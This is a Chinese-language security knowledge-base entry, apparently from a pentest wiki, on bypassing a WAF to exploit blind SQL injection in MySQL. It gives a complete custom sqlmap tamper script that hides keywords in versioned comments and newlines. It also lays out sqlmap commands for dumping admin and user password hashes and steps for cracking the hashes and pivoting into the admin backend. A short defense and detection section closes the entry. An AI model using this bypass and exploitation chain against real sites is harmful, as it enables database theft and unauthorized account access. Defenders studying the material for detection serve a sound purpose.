---
id: web-generic-sqli-versioned-comment-newline-tamper-waf-bypass
title: sqlmap 自定义 tamper：%0a/*!12345select*/ 版本注释+换行充当空白，绕过 WAF 拖出后台账号哈希
type: scenario
domain: web
path: web/generic/sqli
technique: versioned-comment-newline-tamper-waf-bypass
tags:
- web
- sqli
- waf-bypass
- mysql
- sqlmap
- tamper
- inline-comment
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V888
  verified_at: '2026-11-17T03:50:06+08:00'
  notes: 已对照原文13张图片核对：img/01 tamper 脚本逐行一致（仅 database%0a () 的空格已按原图补上）；img/02 sqlmap 输出确认 boolean-based blind 与 AND/OR time-based blind、back-end DBMS MySQL>=5.0.12、database [14 tables]；img/03 dump 出 admin 与普通用户口令哈希。未验证点：WAF 品牌未知（原文未说明），拖库路径按 sqlmap 常规命令复现。
url: /docs/web/generic/sqli/web-generic-sqli-versioned-comment-newline-tamper-waf-bypass/
draft: false
kb_aliases:
- 自定义 tamper 绕 WAF
- /*!12345select*/ 版本注释
- union%0a/*!select*/
- CONCAT%23%0a
- MySQL 内联注释换行 tamper
---

## 一句话结论

后台交互接口的 GET 参数存在布尔/时间盲注（MySQL 5.0.12），WAF 拦截常规关键字；用自定义 sqlmap tamper 把 `UNION SELECT` 改写为 `union%0a/*!12345select*/`、` FROM ` 改写为 `%0a/*!12345from*/`、在 `CONCAT`/`CASE ` 后插入 `%23%0a`、把 `CAST(` 包成 `/*!12345CAST(*/`，以换行代替空格并用 MySQL 可执行注释包裹关键字，即可跑通注入并拖出后台用户名与密码哈希。

## 原理

- WAF 规则通常按 `union\s+select`、`from\s+table` 等“关键字+空白”的正则匹配；MySQL 词法允许用换行、注释替代空格，且 `/*!NNNNN ... */` 是“版本注释”：服务器版本 ≥ NNNNN 时执行注释内内容，否则视为注释。
- 自定义 tamper 把空格藏进版本注释内部并用 `%0a`（换行）分隔关键字：
  ```python
  def tamper(payload, **kwargs):
      if payload:
          payload=payload.replace(" ALL SELECT ","%0a/*!12345select*/")
          payload=payload.replace("UNION SELECT","union%0a/*!12345select*/")
          payload=payload.replace(" FROM ","%0a/*!12345from*/")
          payload=payload.replace("CONCAT","CONCAT%23%0a")
          payload=payload.replace("CASE ","CASE%23%0a")
          payload=payload.replace("CAST(","/*!12345CAST(*/")
          payload=payload.replace("DATABASE ()","database%0a ()")
      return payload
  ```
  WAF 看到的是被注释/换行打断的字符串，MySQL 则按“注释即空白”还原语义：`union%0a/*!12345select*/` ≡ `union select`。
- `CONCAT`/`CASE ` 后插 `%23%0a`（`#` 加换行）用于打断 WAF 的“函数名+括号”匹配；`/*!12345CAST(*/` 让 `CAST(` 的括号检测失配；`database%0a ()` 用换行隔开函数名与括号。
- 版本号 12345 需 ≤ 目标 MySQL 版本；本案例 MySQL 5.0.12 仍可执行（12345 < 50012）。
- 注入类型为布尔盲注与时间盲注（sqlmap 识别），最终枚举 14 张表并 dump 出 admin 与普通用户记录，普通用户口令可被破解，成为后续登录后台的入口。

## 触发条件

- 目标为 MySQL（版本满足版本注释号），存在可注入参数（案例为后台交互的 GET 参数）。
- WAF 按关键字+空白/函数括号做正则拦截，但不解析 `/*!...*/` 内部内容、也不把 `%0a` 视作空白。
- 可通过 sqlmap `--tamper` 使用自定义脚本（或等价手工改写）发送 payload。

## 利用步骤

1. Burp 历史记录/爬取中找到与后台交互的可疑参数，手工测试单引号/布尔条件确认注入与 WAF 拦截特征。
2. 编写或加载上述 tamper 脚本，先用 `sqlmap -u "<url>" --tamper=custom.py --technique=BT` 验证注入类型（布尔/时间盲注）。
3. 枚举库表：`--dbs --tables`，案例获得 14 张表。
4. dump 用户表：`-T users -C username,password --dump`；高权限管理员哈希可能无法破解，优先破解普通账号。
5. 用破解出的普通账号登录后台，继续寻找上传/越权点（见关联卡），把注入点作为入口而非终点。

## PoC

```python
#!/usr/bin/env python
from lib.core.enums import PRIORITY
from lib.core.settings import UNICODE_ENCODING
__priority__ = PRIORITY.LOW
def dependencies():
    pass
def tamper(payload, **kwargs):
    if payload:
        payload=payload.replace(" ALL SELECT ","%0a/*!12345select*/")
        payload=payload.replace("UNION SELECT","union%0a/*!12345select*/")
        payload=payload.replace(" FROM ","%0a/*!12345from*/")
        payload=payload.replace("CONCAT","CONCAT%23%0a")
        payload=payload.replace("CASE ","CASE%23%0a")
        payload=payload.replace("CAST(","/*!12345CAST(*/")
        payload=payload.replace("DATABASE ()","database%0a ()")
    return payload
```

```bash
sqlmap -u "http://target/<vuln-param>=1" --tamper=this.py --technique=BT --dbs
# 案例输出：back-end DBMS: MySQL >= 5.0.12；database: <db> [14 tables]
# dump users 表得到 admin 与普通用户的口令哈希，普通用户口令被破解
```

## 变体与关联

- 变体：不同 WAF 的拦截粒度不同，可把注释组合/版本号/`%23%0a` 位置作为 fuzz 维度；`/**/`、`/*!*/`、`--+`、`#%0a` 都是常见空白替代。
- 关联：[[web-generic-sqli-safedog-inline-comment-newline-info-schema]]——安全狗场景下 `/*!10440union%0aselect*/` 与内联注释换行爆表，同属版本注释+换行绕 WAF，本卡为可复用 tamper 脚本形态且 WAF 品牌未知。
- 关联：[[web-generic-sqli-sqlmap-tamper-chain-waf-bypass]]——多 tamper 串联的通用思路。
- 关联：[[web-generic-auth-admin-users-role-grant-missing-role-check]]——本注入拿到的低权账号在后台越权提权。
- 边界：WAF 若解析版本注释内部或统一把换行归一为空白则失效；MySQL 版本低于注释号时注释不执行。

## 检测与防御

- 参数化查询/预编译从根上消除注入；WAF 对 `/*!`、`%0a`、`%23`、注释嵌套等做归一化后再匹配，并升级规则到解析注释内部关键字。
- 数据库账号最小权限，用户口令使用强哈希（bcrypt/argon2）降低拖库后爆破成功率。
- 检测：请求中出现 `/*!12345`、`%0a/*!`、`union%0a`、`CONCAT%23`、`DATABASE%0a()` 等特征；sqlmap 默认 UA/高频盲注请求。
